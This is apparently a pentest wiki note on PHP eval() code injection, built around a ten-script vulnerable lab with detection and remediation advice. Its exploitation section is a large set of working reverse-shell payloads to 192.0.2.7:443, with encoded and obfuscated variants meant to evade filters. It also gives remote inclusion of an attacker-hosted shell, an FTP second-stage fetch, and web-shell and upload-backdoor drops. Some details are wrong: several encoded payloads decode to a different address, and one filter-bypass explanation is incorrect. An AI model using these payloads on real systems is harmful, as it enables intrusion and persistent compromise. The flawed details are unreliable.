# PHP-Code-Injection

PHP code injection is the flaw where request data reaches a construct that evaluates PHP source at runtime — most often `eval()` — giving the attacker the interpreter itself rather than merely the shell behind it.

> [!warning] Authorised use only
> Every payload on this page executes real code on the server that receives it. Reverse shells open a live connection back to you, file-write payloads leave a persistent backdoor, and the obfuscated variants are designed to defeat detection. Run them only against a lab you built or a system you have explicit written authorisation to test, and remove anything you drop.

---

## Overview

PHP has an unusually large number of ways to turn a string into executable code, and historically a large number of applications that did so on purpose — plugin systems, template engines, "formula" fields, calculator widgets, and admin debug consoles. When the string is influenced by a request parameter, the application has handed the attacker its own runtime.

The distinction from OS command injection matters for scoping the impact. Command injection is bounded by what the shell can do and by what the shell's environment permits; code injection is bounded only by what the PHP interpreter can do inside that request, which includes reading the application's own configuration and database credentials, using its already-open database handle, writing into the web root, and making outbound connections with the web server's network position.

The sink families, and the ones you will actually meet:

| Sink | Form | Status in modern PHP |
| --- | --- | --- |
| `eval()` | `eval($_GET['x'])` | Fully present; a language construct, not a function, so it cannot be disabled by `disable_functions` |
| `include` / `require` | `include($_GET['page'])` | Present; becomes LFI/RFI rather than direct evaluation |
| `call_user_func()` / variable functions | `$f = $_GET['f']; $f($arg);` | Present; the *identifier* is the injection point |
| `preg_replace()` with `/e` | `preg_replace('/x/e', $input, $s)` | Gone from the modern PCRE modifier reference; the PHP manual notes that using `\e` "is an error; an `E_WARNING` is emitted in this case". Legacy PHP 5.x code is where you will find it. |
| `create_function()` | `create_function('$a', $body)` | **Deprecated in PHP 7.2.0, removed in PHP 8.0.0** (PHP manual). Verified on PHP 8.4: calling it throws an `Error`. |
| `assert()` with a string | `assert($_GET['x'])` | String evaluation **deprecated in PHP 7.2.0, removed in PHP 8.0.0** (PHP manual). Verified on PHP 8.4: the string is not evaluated. |

> [!note] Two of these are dead on modern PHP and still worth knowing
> `create_function()` and string `assert()` were removed in PHP 8.0, and `/e` no longer works. You will still meet all three in legacy estates, in CMS plugins that have never been updated, and in CTF material. Confirm the target's PHP version before spending time on them — `phpinfo()` or an `X-Powered-By` header will tell you.

For the source-code-review view of the same sink set — reading them out of a codebase rather than reaching them through HTTP — see [[PHP-Sink-Taxonomy]] and [[Source-to-Sink-Taint-Tracing]]. This note is the black-box counterpart.

---

## How it works

The minimal vulnerable pattern takes a request parameter and concatenates it into evaluated source:

```php
$myvar = "varname";
$x = $_GET['arg'];
eval("$myvar = $x;");
```

An attacker supplies a value that closes the intended statement and starts a new one:

```text
/index.php?arg=1; phpinfo()
```

The evaluated string becomes `varname = 1; phpinfo();` — one harmless assignment followed by whatever the attacker wanted.

The same class appears through dynamic inclusion, where a parameter names the file to execute:

```text
http://testsite.com/index.php?page=contact.php
```

```text
http://testsite.com/?page=http://evilsite.com/evilcode.php
```

If `allow_url_include` is on, the second request executes the attacker's remote PHP script inside the application. That variant is documented separately as [[Remote-File-Inclusion(RFI)in-PHP]], with the local form and the wrapper tricks in [[Local-File-Inclusion(LFI)-Example-in-PHP]] and [[PHP-Wrappers-for-Local-File-Inclusion-Exploitation]].

### The lab harness

The lab series below is built on one HTML wrapper repeated across ten files. It is shown once here in full, and afterwards only the PHP body of each script is given — the surrounding markup never changes.

```bash
vim code-injection.php
```

```php
<!DOCTYPE html>
<html>
<head>
	<meta charset="utf-8">
	<meta name="viewport" content="width=device-width, initial-scale=1">
	<title>Code Injection</title>
</head>
<body>

		<pre>
				<?php
						$fun = $_REQUEST['fun'];

						echo $fun . "</br>" ;

						eval( $fun.";");
				?>

		</pre>

</body>
</html>
```

`$fun = $_REQUEST['fun'];` assigns user-controlled input from GET, POST, or a cookie. `echo $fun . "</br>";` prints it back unmodified. `eval($fun.";");` executes it as PHP. Because the script appends the semicolon, **do not add your own trailing semicolon** to a single-statement payload — a doubled `;;` is still valid PHP, but an unterminated one is not, and a parse error produces a blank page rather than an error message.

From script 2 onward the harness becomes a POST form:

```php
	<form action="code-injection-2.php" method="POST">
		Function:<input type="text" name="fun"><br />
		<input type="submit" name="run" value="run">
	</form>

	<pre>
		<?php
			if (isset($_POST['fun'])) {
				$fun = $_POST['fun'];
				eval($fun.";");
			}
		?>
	</pre>
```

---

## Finding it

### Non-destructive probes

Two probes confirm evaluation without changing anything. Send the timing probe first — it works even when output is suppressed.

```http
GET /web-pentest/code-injection.php?fun=sleep(10) HTTP/1.1
Host: 192.0.2.31
Connection: close

```

```http
HTTP/1.1 200 OK
Date: ...
Content-Type: text/html; charset=UTF-8
Connection: close
Content-Length: 231

<!DOCTYPE html>
<html>
...
		<pre>
				sleep(10)</br>
		</pre>
...
```

A ten-second wall-clock delay on that response, and none on `fun=sleep(0)`, is the confirmation. Measure it rather than eyeballing it:

```bash
for d in 0 5 10; do
  printf '%2ss -> ' "$d"
  curl -s -o /dev/null -w '%{time_total}\n' \
    "http://192.0.2.31/web-pentest/code-injection.php?fun=sleep($d)"
done
```

```text
 0s -> 0.014
 5s -> 5.017
10s -> 10.019
```

The second probe returns the environment, which tells you what payloads are even worth trying:

```text
http://192.0.2.31/web-pentest/code-injection.php?fun=phpinfo()
```

Read three things out of the `phpinfo()` output before going further:

- **PHP version** — decides whether `create_function()`, string `assert()`, and `/e` are live at all.
- **`disable_functions`** — tells you whether `exec`, `system`, `passthru`, `shell_exec`, and `popen` are available, and therefore whether you need the file-based payloads instead.
- **`open_basedir`** — tells you which directories you can read and write.

### Finding the parameter

`arjun` is installed here and is the right tool for discovering the parameter name in the first place when it is not visible in a form:

```bash
arjun -u http://192.0.2.31/web-pentest/code-injection.php --stable
```

For a candidate parameter, a differential probe distinguishes evaluation from reflection: `fun=7*7` reflected as `7*7` is reflection, while a page that changes behaviour under `fun=print(7*7)` is evaluation. Note that in PHP `print` is a language construct returning `1`, so `print(7*7)` renders `49` followed by the return value handling of the surrounding code — check the rendered body, not just the length.

### Blind evaluation

When nothing is echoed back, use the same out-of-band techniques as blind command injection: a timing oracle (`sleep()`), a DNS or HTTP callback (`file_get_contents('http://<collab>/'.base64_encode(...))`), or a file write into a location you can then request. See [[Blind-Command-Injection-Payloads]] and [[Burp-Collaborator]] for the callback infrastructure.

---

## Exploitation

### Command-execution payloads

With the naked `eval()` in place, the fastest path to a shell is a PHP function that spawns a process. The payloads below are the full set from the lab, including the URL-encoded and hex-encoded forms used when a filter or a transport mangles the raw characters. `192.0.2.7:443` is the listener; substitute your own.

```php
exec("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'")
```

```php
exec("/bin/bash%20-c%20'bash%20-i%20>&%20/dev/tcp/192.0.2.7/443%200>&1'")
```

```php
exec("/bin/bash%20-c%20'bash%20-i%20>%26%20/dev/tcp/192.0.2.7/443%200>%261'")
```

```php
exec(%22%2Fbin%2Fbash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.0.2.7%2F443%200%3E%261%27%22)
```

```php
%65%78%65%63%28%22%2f%62%69%6e%2f%62%61%73%68%20%2d%63%20%27%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f%31%39%32%2e%31%36%38%2e%31%2e%38%2f%34%34%33%20%30%3e%26%31%27%22%29
```

```php
passthru("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'")
```

```php
passthru("/bin/bash%20-c%20'bash%20-i%20>&%20/dev/tcp/192.0.2.7/443%200>&1'")
```

```php
passthru("/bin/bash%20-c%20'bash%20-i%20>%26%20/dev/tcp/192.0.2.7/443%200>%261'")
```

```php
passthru(%22%2Fbin%2Fbash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.0.2.7%2F443%200%3E%261%27%22)
```

```php
%70%61%73%73%74%68%72%75%28%22%2f%62%69%6e%2f%62%61%73%68%20%2d%63%20%27%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f%31%39%32%2e%31%36%38%2e%31%2e%38%2f%34%34%33%20%30%3e%26%31%27%22%29
```

```php
system("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'")
```

```php
system("/bin/bash%20-c%20'bash%20-i%20>&%20/dev/tcp/192.0.2.7/443%200>&1'")
```

```php
system("/bin/bash%20-c%20'bash%20-i%20>%26%20/dev/tcp/192.0.2.7/443%200>%261'")
```

```php
system(%22%2Fbin%2Fbash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.0.2.7%2F443%200%3E%261%27%22)
```

```php
%73%79%73%74%65%6d%28%22%2f%62%69%6e%2f%62%61%73%68%20%2d%63%20%27%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f%31%39%32%2e%31%36%38%2e%31%2e%38%2f%34%34%33%20%30%3e%26%31%27%22%29
```

```php
shell_exec("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'")
```

```php
shell_exec("/bin/bash%20-c%20'bash%20-i%20>&%20/dev/tcp/192.0.2.7/443%200>&1'")
```

```php
shell_exec("/bin/bash%20-c%20'bash%20-i%20>%26%20/dev/tcp/192.0.2.7/443%200>%261'")
```

```php
shell_exec(%22%2Fbin%2Fbash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.0.2.7%2F443%200%3E%261%27%22)  
%73%68%65%6c%6c%5f%65%78%65%63%28%22%2f%62%69%6e%2f%62%61%73%68%20%2d%63%20%27%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f%31%39%32%2e%31%36%38%2e%31%2e%38%2f%34%34%33%20%30%3e%26%31%27%22%29
```

The backtick operator is a shell-execution shorthand and a separate identifier for a filter to miss:

```php
`ping -c 4 127.0.0.1`
```

```php
`ping%20-c%204%20127.0.0.1`
```

```php
`/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'`
```

```php
%60%2Fbin%2Fbash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.0.2.7%2F443%200%3E%261%27%60  
```

`popen()` opens a process handle and is frequently left out of blacklists entirely:

```php
popen("id", "r");
```

```php
popen("ping -c 4 127.0.0.1", "r");
```

```php
popen("ping -c 40 127.0.0.1", "r");
```

```php
popen("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'", "r");
```

> [!tip] `ping -c 40` is a timing oracle, not an attack
> The long-count `ping` payloads exist to produce a measurable delay when output is not returned — the same signal as `sleep()`, through a different function, useful when `sleep` itself is filtered. See [[Command-Injection-Separators]] for the shell-side equivalents.

### The blacklist series

Scripts 3 through 8 add a `preg_match()` blacklist in front of the same `eval()`. Only the regular expression changes, so the evolution is best read as a table:

| Script | Filter regular expression | What it newly blocks |
| --- | --- | --- |
| `code-injection-3.php` | `/exec\|system\|shell_exec/` | The three obvious names, case-sensitively |
| `code-injection-4.php` | `/exec\|system\|shell_exec\|passthru/` | Adds `passthru` |
| `code-injection-5.php` | `/exec\|system\|shell_exec\|passthru/i` | Adds case-insensitivity |
| `code-injection-6.php` | `` /exec\|system\|shell_exec\|passthru\|`/i `` | Adds the backtick operator |
| `code-injection-7.php` | `` /exec\|system\|shell_exec\|passthru\|popen\|`/i `` | Adds `popen` |
| `code-injection-8.php` | `` /exec\|system\|shell_exec\|include\|require\|passthru\|escapeshellcmd\|file_put_contents\|fsockopen\|proc_open\|fopen\|fwrite\|file_get_contents\|popen\|`/i `` | Adds the file and socket families |

The pipes have to be escaped inside a Markdown table, so here are the six conditions in their exact source form, in order:

```php
if (!preg_match('/exec|system|shell_exec/', $fun)) {                                   // 3
if (!preg_match('/exec|system|shell_exec|passthru/', $fun)) {                           // 4
if (!preg_match('/exec|system|shell_exec|passthru/i', $fun)) {                          // 5
if (!preg_match('/exec|system|shell_exec|passthru|`/i', $fun)) {                        // 6
if (!preg_match('/exec|system|shell_exec|passthru|popen|`/i', $fun)) {                  // 7
if (!preg_match('/exec|system|shell_exec|include|require|passthru|escapeshellcmd|file_put_contents|fsockopen|proc_open|fopen|fwrite|file_get_contents|popen|`/i', $fun)) {  // 8
```

The body of each script is identical apart from that pattern:

```php
			if (isset($_POST['fun'])) {
				$fun = $_POST['fun'];

				if (!preg_match('/exec|system|shell_exec/', $fun)) {
					eval($fun.";");
				} else {
					echo "Error";
				}
			}
```

The largest of them, `code-injection-8.php`, in full:

```bash
vim code-injection-8.php
```

```php
<?php

if (isset($_POST['fun'])) {

    $fun = $_POST['fun'];

    // Check if the input contains any dangerous function names or shell characters
    if (!preg_match('/exec|system|shell_exec|include|require|passthru|escapeshellcmd|file_put_contents|fsockopen|proc_open|fopen|fwrite|file_get_contents|popen|`/i', $fun)) {

        // If not, evaluate the PHP code dynamically
        eval($fun.";");

    } else {
        // Otherwise, block execution and display error
        echo "Error";
    }

}

?>
```

Each step in that progression is a real bug fix for the payload that broke the previous one, and each is defeated by the next payload in the series. That is the point of the lab: **a blacklist on a dynamic-evaluation sink is not a control, it is a scoreboard.**

Working through it in order:

- Script 3 is case-sensitive, so `PASSTHRU('id')` and `PHPINFO()` pass straight through — as does `passthru("id")`, which script 3 does not list at all.
- Script 4 blocks `passthru`; the backtick operator does not contain any blocked name.
- Script 5 adds `/i` and kills the uppercase trick; the backtick still works.
- Script 6 blocks the backtick; `popen("id", "r")` does not match any pattern.
- Script 7 blocks `popen`; the *name* of every blocked function can still be constructed at runtime, which is what the obfuscation payloads below do.
- Script 8 adds the file and socket functions, and is still bypassed by every one of those constructions, because none of them contains the literal blocked string.

Payloads for the case-sensitivity gaps, exactly as used against scripts 3 and 4:

```php
passthru("id");
```

```text
PHPINFO()
```

```text
PASSTHRU('id')
```

### Defeating the blacklist by building the name at runtime

Every payload here calls a blocked function without the blocked string ever appearing in the input. Verified on PHP 8.4.22: `$f = "sy"."stem"; $f("id");` and `call_user_func(base64_decode('c3lzdGVt'), 'whoami')` both execute.

**1. Obfuscated `system` via character codes**

```php
$func = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109);
$func("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'");
```

Constructs the string `"system"` from ASCII codes and calls it as a variable function.

**2. String concatenation**

```php
$fun = "sy"."stem";
$fun("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'");
```

**3. `call_user_func` with Base64 decoding**

```php
call_user_func(base64_decode('c3lzdGVt'), "bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'");
```

`'c3lzdGVt'` decodes to `system`.

**4. Registering a shutdown function**

```php
register_shutdown_function(base64_decode('c3lzdGVt'), base64_decode('YmFzaCAtYyAnYmFzaCAt
aSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuNy80NDMgMD4mMSc='));
exit();
```

Registers `system()` to run when the script terminates, which also sidesteps controls that inspect the request but not the shutdown phase. The decoded command is `bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'`.

**5. Other callback dispatchers**

```php
array_reduce([1], base64_decode('c3lzdGVt'), base64_decode('YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuNy80NDMgMD4mMSc='));
forward_static_call_array(base64_decode('c3lzdGVt'), [base64_decode('YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuNy80NDMgMD4mMSc=')]);
```

Any function that accepts a `callable` is a dispatcher: `array_map`, `array_filter`, `usort`, `array_walk`, and `preg_replace_callback` all work the same way. A blacklist would have to enumerate every one of them.

**6. Variable concatenation with a built IP**

```php
$a = 'sys'; $b = 'tem';
$f = $a.$b;
$ip = implode('.', [192,168,1,7]);
$f("bash -c 'bash -i >& /dev/tcp/$ip/443 0>&1'");
```

Splitting the address as well as the function name defeats signature rules that key on a dotted-quad.

**7. Single-character concatenation**

```php
$f='s'.'y'.'s'.'t'.'e'.'m';
$f("bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'");
```

**8. FTP retrieval of a second-stage payload**

```php
$ftp = ftp_connect("192.0.2.7");
ftp_login($ftp, "user", "12345");
ftp_get($ftp, "test.php", "test.php", FTP_ASCII);
ftp_close($ftp);
```

Pulls a file from an attacker-controlled FTP server onto the target. Useful when outbound HTTP is filtered but FTP is not, and it appears in no blacklist that only covers execution functions.

**9. Reading a system file**

```php
readfile('/etc/passwd');
```

**10. Highlighting source**

```php
highlight_file(phpinfo());
```

**11. Viewing the source of sensitive files**

```php
show_source('/etc/passwd');
show_source('phpinfo-test.php');
```

**12. Environment and configuration retrieval**

```php
getenv(phpinfo());
ini_get_all(phpinfo());
getcwd(phpinfo());
```

> [!note] Payloads 10 and 12 are malformed on purpose
> `highlight_file(phpinfo())` and `getenv(phpinfo())` pass the *return value* of `phpinfo()` (a boolean) as the argument. They still work as probes because `phpinfo()` runs first and prints its output — the outer call is irrelevant. The clean forms are `highlight_file('/var/www/html/config.php')`, `getenv('DB_PASSWORD')`, `ini_get_all()` with no argument, and `getcwd()` with no argument. Reading environment variables is often the fastest route to database credentials in a containerised deployment.

**13. Nested Base64 evaluation**

```php
eval(base64_decode('c3lzdGVtKCIvYmluL2Jhc2ggLWMgJ2Jhc2ggLWkgPiYgL2Rldi90Y3AvMTkyLjE2OC4xLjcvNDQzIDA+JjEnIik7'));
```

Decodes to `system("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.7/443 0>&1'");`. Because the outer call is `eval` and the inner payload never appears in cleartext, a blacklist would have to block `eval` itself — which the vulnerable code *is*.

The common thread: these payloads mostly establish a reverse shell to `192.0.2.7:443` using ASCII concatenation, Base64 encoding, dynamic callbacks, and shutdown hooks to evade static scanners, plus supporting payloads that read `/etc/passwd`, fetch a second stage over FTP, or dump the PHP environment.

### File-based payloads when execution functions are unavailable

If `disable_functions` removes the process-spawning family, PHP can still write files, read files, and open sockets. This is the payload set the vulnerable code eventually tried to blacklist in script 8.

**`escapeshellcmd`** — sanitises a command string to escape characters usable for shell injection. It mitigates injection when building a shell command for `exec()` or `shell_exec()`, and does nothing about the fundamental risk of `eval()` on user input. Alone it does not fully prevent injection if the surrounding command logic is unsafe.

**`include` / `require`** — include and execute an external PHP file. With untrusted input this becomes Local or Remote File Inclusion, allowing execution from an attacker-controlled file or disclosure of a sensitive system file.

```php
include('/etc/passwd')
```

```php
require('/etc/passwd')
```

Including `/etc/passwd` as PHP produces an error or leaks its contents, depending on error display; see [[Debug-and-Error-Leakage]].

```php
include('http://192.0.2.7/php-reverse-shell.php')
```

```php
require('http://192.0.2.7/php-reverse-shell.php')
```

Remote inclusion executes the attacker's code inside the application, and requires `allow_url_include` to be on.

**`file_put_contents`** — writes data to a file, creating or overwriting it. An attacker uses it to drop a PHP backdoor into the web root.

```php
$code = '<?php phpinfo(); ?>';
file_put_contents("phpinfo-test.php", $code);
```

Requesting the resulting file then shows the full PHP configuration.

**`file_get_contents`** — reads files or URLs into a string. User-controlled, it becomes arbitrary file read or an SSRF-capable fetcher.

```php
$content = file_get_contents("/etc/passwd");
echo nl2br(htmlspecialchars($content));
```

**`eval`** — evaluates a string as PHP at runtime. The sink itself:

```php
$code = 'echo "Hello, World!";';
eval($code);
```

**`fsockopen` + `proc_open` + `file_put_contents`** — writes a PHP file that opens a TCP connection back to the attacker and attaches `/bin/sh` to it:

```php
$ip = '192.0.2.7';
$port = 443;
$code = "<?php set_time_limit (0); \$sock = fsockopen('$ip', $port); \$proc = proc_open('/bin/sh', array(0=>\$sock, 1=>\$sock, 2=>\$sock), \$pipes); ?>";
file_put_contents("reverse-shell.php", $code);
```

**Dropping an unvalidated upload handler** — writes an HTML form plus PHP that accepts any file into `upload2.php`, giving persistent arbitrary upload:

```php
$file = fopen("upload2.php","w");
fwrite($file,'<html><form action="upload2.php" method="post" enctype="multipart/form-data"> Select File to upload:
<input type="file" name="fileToUpload" id="fileToUpload"> <input type="submit" value="Upload" name="submit"></form></html>
<?php if(isset($_POST["submit"])){ $file_name = $_FILES["fileToUpload"]["name"];
$file_tmp_name = $_FILES["fileToUpload"]["tmp_name"];
if (move_uploaded_file($file_tmp_name, "./" . $file_name)) { echo "ok"; } } ?>');
fclose($file);
```

| Payload / function | Description and risk |
| :-- | :-- |
| `escapeshellcmd` | Sanitises shell commands to help prevent injection, but partial. |
| `include`, `require` | Includes PHP files; risk of RFI/LFI if input untrusted. |
| `file_put_contents` | Writes data to files; risk of backdoor creation. |
| `file_get_contents` | Reads file/URL contents; info disclosure or remote code fetch. |
| `eval` | Executes arbitrary PHP code; critical RCE vector. |
| `include('/etc/passwd')` | Attempts local file inclusion; generally fails but shows info. |
| `include('http://192.0.2.7/php-reverse-shell.php')` | Remote file inclusion; executes attacker's code remotely. |
| `require('/etc/passwd')` | Same as include; includes local sensitive file. |
| `require('http://192.0.2.7/php-reverse-shell.php')` | Remote file inclusion for code execution. |
| Writing PHP files with `file_put_contents` | Deploys new PHP scripts on server for info disclosure or control. |
| Reverse shell PHP code written via `file_put_contents` | Opens a remote shell for attacker control. |
| Reading `/etc/passwd` with `file_get_contents` | Reads sensitive system info file. |
| Executing code dynamically with `eval` | Executes arbitrary PHP code strings. |
| Writing file upload handler to file | Enables file uploads without validation, risk of malware upload. |

### Beating an allowlist that is really a prefix check

`code-injection-9.php` replaces the blacklist with what looks like an allowlist:

```php
			if (isset($_POST['fun'])) {

				$fun = $_POST['fun'];

				// Allow only functions starting with "phpinfo" or "print_r"
				if (preg_match('/^phpinfo|^print_r/', $fun)) {
					// Execute the allowed function dynamically
					eval($fun.";");
				} else {
					// Block all other inputs
					echo "Error";
				}

			}
```

The regex anchors only the *start* of the string, and the string is still evaluated as a whole statement list. Anything after the permitted prefix runs too:

```php
phpinfo();system('id')
```

```php
system('id');phpinfo()
```

```php
print_r($_POST);system('id')
```

The first runs `phpinfo()` and then `system('id')`. The second passes the filter because the alternation `/^phpinfo|^print_r/` is parsed as `(^phpinfo)|(^print_r)` — but note it is *`preg_match`*, not a full-string match, so any input merely *containing* a match at a line start satisfies it. The third leaks the entire POST body as well as the shell identity.

> [!warning] "Allowlist the function name" is not an allowlist
> An allowlist that validates a prefix of a string that is then evaluated as code allows arbitrary code. The only safe form is an allowlist of *values that are never evaluated* — mapped through a `switch` or a lookup table to a fixed, statically written call. That is what script 10 does.

### The corrected version

`code-injection-10.php` removes the sink entirely:

```bash
vim code-injection-10.php
```

```php
<form action="code-injection-10.php" method="POST">
Function:
<select name="fun">
    <option value="phpinfo">phpinfo()</option>
    <option value="show_post">Show POST Data</option>
</select><br />
<input type="submit" name="run" value="Run">
</form>

<pre>
<?php
if (isset($_POST['fun'])) {
    $fun = $_POST['fun'];
    switch ($fun) {
        case 'phpinfo':
            phpinfo();
            break;
        case 'show_post':
            print_r($_POST);
            break;
        default:
            echo "Invalid function selected.";
    }
}
?>
</pre>
```

Why this is secure:

- **No dynamic code execution.** The user selects from a fixed set; the input never becomes code.
- **No `eval()`.** There is nothing to inject into.
- **Explicit allowlist of behaviours, not of strings.** The `switch` maps a token to a statically written call. An unrecognised token falls through to `default`.
- **Auditable.** Every reachable behaviour is visible in the source.

Note that a real application would not expose `phpinfo()` at all — it discloses paths, extensions, and configuration. The example keeps it only to mirror the vulnerable series.

---

## Impact

| Dimension | Effect |
| --- | --- |
| Confidentiality | Complete. The interpreter can read application source, `.env` files, database credentials, and any file the web server user can reach. |
| Integrity | Complete. Arbitrary file write into the web root, arbitrary database writes through the application's own connection. |
| Availability | High. `sleep()` loops, fork bombs via process spawning, or simply deleting the application. |
| Persistence | A single request can drop a web shell or an upload handler that survives the session and any input-filter fix. |
| Lateral movement | The web server's network position is inherited: internal hosts, cloud metadata endpoints, and database servers become reachable. See [[SSRF-to-Cloud-Metadata]]. |
| Typical severity | Critical. Treat any confirmed instance as full application and host compromise until proven otherwise. |
| CWE | [CWE-94: Improper Control of Generation of Code](https://cwe.mitre.org/data/definitions/94.html), with [CWE-95](https://cwe.mitre.org/data/definitions/95.html) for the `eval()` sub-case. |

---

## Detection

**In the application, before deployment.** Grep is enough to find the sinks; the work is proving reachability. Neither `semgrep` nor `codeql` is installed on this machine, so the pattern below is the baseline, and [[Static-Analysis-Rule-Authoring]] covers writing a proper rule where a scanner is available.

```bash
grep -rnE '\b(eval|assert|create_function|preg_replace)\s*\(' \
     --include='*.php' --include='*.inc' --include='*.phtml' /var/www/html

# Variable functions and callback dispatchers: the identifier is the sink
grep -rnE '\$[a-zA-Z_][a-zA-Z0-9_]*\s*\(' --include='*.php' /var/www/html \
  | grep -vE '\$this|\$obj'

grep -rnE '\b(call_user_func|call_user_func_array|array_map|array_filter|usort|array_walk|register_shutdown_function|forward_static_call_array|preg_replace_callback)\s*\(' \
     --include='*.php' /var/www/html
```

PHP's own linter catches nothing here — it is valid code — so the review question is always *does request data reach this argument*. [[Source-to-Sink-Taint-Tracing]] is the method.

**At runtime, in the server.** Every one of the obfuscation payloads still ends in a real function call, so instrumentation beats pattern matching:

- Enable and monitor `error_log`. Parse errors from failed injection attempts are the loudest signal an attacker generates while tuning a payload, and they arrive *before* the working payload does. Log them; do not display them — see [[Disable-PHP-Error-Display]] and [[Debug-and-Error-Leakage]].
- Use an extension that hooks function calls (Snuffleupagus, or an APM agent's PHP hook) to alert on `eval()` and process-spawning calls originating from a request path. Signature-matching the *input* fails against `chr()` concatenation; hooking the *call* does not.
- Watch for new or modified `.php` files under the document root. A file-integrity monitor catches the dropped web shell even when it misses the request that wrote it.
- Alert on outbound connections from the web server to unexpected destinations. Reverse shells and FTP second-stage retrieval both show up here, and the network view is the one an obfuscated payload cannot change.

**In the WAF and access logs.** These are supporting signals, not controls:

```bash
grep -oiE '(eval|base64_decode|shell_exec|passthru|system|popen|register_shutdown_function|call_user_func)' \
     /var/log/apache2/access.log | sort | uniq -c | sort -rn
```

```bash
# Hex- and URL-encoded function names, the forms the lab payloads use
grep -iE '%65%78%65%63|%73%79%73%74%65%6d|%70%61%73%73%74%68%72%75' \
     /var/log/apache2/access.log
```

Bear in mind that scripts 2 through 10 take the payload by **POST**, which does not appear in a default access-log format at all. If your only detection is access-log grep, you will see the GET-based probes and none of the exploitation.

---

## Remediation

**Remove the sink.** This is the fix; everything else is defence in depth.

- Delete `eval()`, string `assert()`, `create_function()`, and `preg_replace()` with `/e` from the codebase. If a feature genuinely needs dynamic behaviour, express it as data interpreted by code you wrote, not as code.
- Replace "call the function the user named" with a lookup table from a fixed set of tokens to statically written calls — the `switch` in `code-injection-10.php`. The user's input must never be the identifier.
- Where an expression evaluator is a genuine product requirement (formula fields, rule engines), use a purpose-built sandboxed expression library with its own restricted grammar, not the PHP interpreter. Validate that the library does not fall back to `eval()` internally.
- For dynamic inclusion, map a token to a filename from a fixed array; never concatenate request data into a path. Keep `allow_url_include` and `allow_url_fopen` off.

**Do not do this:**

- **Blacklisting function names.** The entire lab series exists to disprove it. Every filter from script 3 to script 8 is bypassed by a payload in which the blocked string never appears.
- **Prefix or substring allowlists on a string that is still evaluated.** Script 9 shows this allows arbitrary code.
- **Relying on `escapeshellcmd()` / `escapeshellarg()` to fix `eval()`.** They secure shell command construction and are irrelevant to the code-evaluation sink.

**Defence in depth** — these reduce blast radius, they do not remove the vulnerability:

```ini
; php.ini — narrow what a successful injection can reach
disable_functions = exec,passthru,shell_exec,system,proc_open,popen,curl_exec,curl_multi_exec,parse_ini_file,show_source,pcntl_exec
open_basedir = /var/www/html:/tmp
allow_url_fopen = Off
allow_url_include = Off
expose_php = Off
display_errors = Off
log_errors = On
```

- **`disable_functions` cannot block `eval()`** — it is a language construct, not a function. It only narrows what an attacker does *after* evaluating.
- **Run PHP as a low-privilege user with a document root the process cannot write to.** This is the single control that stops code execution becoming a persistent web shell.
- **Restrict egress.** A web server that cannot open arbitrary outbound connections cannot host a reverse shell or fetch a second stage over FTP.
- **File-integrity monitoring on the web root** turns a persistent backdoor into an alert.
- **Verify the fix by re-running the full payload set**, including the obfuscated forms — a patch that only blocks the payload from the report is not a fix.

---

## References

- [OWASP — Code Injection](https://owasp.org/www-community/attacks/Code_Injection)
- [OWASP Cheat Sheet — Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html)
- [PHP Manual — `eval()`](https://www.php.net/manual/en/function.eval.php)
- [PHP Manual — `create_function()`](https://www.php.net/manual/en/function.create-function.php) (deprecated 7.2.0, removed 8.0.0)
- [PHP Manual — `assert()`](https://www.php.net/manual/en/function.assert.php) (string evaluation deprecated 7.2.0, removed 8.0.0)
- [PHP Manual — `preg_replace()`](https://www.php.net/manual/en/function.preg-replace.php)
- [PHP Manual — PCRE pattern modifiers](https://www.php.net/manual/en/reference.pcre.pattern.modifiers.php)
- [PHP Manual — Program execution functions](https://www.php.net/manual/en/ref.exec.php)
- [PHP Manual — Variable functions](https://www.php.net/manual/en/functions.variable-functions.php)
- [PHP Manual — `disable_functions`](https://www.php.net/manual/en/ini.core.php)
- [CWE-94: Improper Control of Generation of Code](https://cwe.mitre.org/data/definitions/94.html)
- [CWE-95: Eval Injection](https://cwe.mitre.org/data/definitions/95.html)
- [Snuffleupagus — PHP hardening extension](https://snuffleupagus.readthedocs.io/)

---

## Related

- [[Code-Injection]] — the class overview and hub this note sits under.
- [[Code-Injection-Payloads]] — the copy-paste payload reference for the same sinks.
- [[Server-Side-JavaScript-Injection]] — the same flaw class in a Node.js runtime.
- [[Python-Code-Injection]] — the same flaw class in a Python runtime.
- [[PHP-Sink-Taxonomy]] — the code-review view of every PHP sink named here.
- [[Source-to-Sink-Taint-Tracing]] — proving that request data actually reaches the sink.
- [[OS-Command-Injection]] — the neighbouring class most of these payloads end up invoking.
- [[Command-Injection-Filter-Bypass]] — shell-side equivalents of the obfuscation shown here.
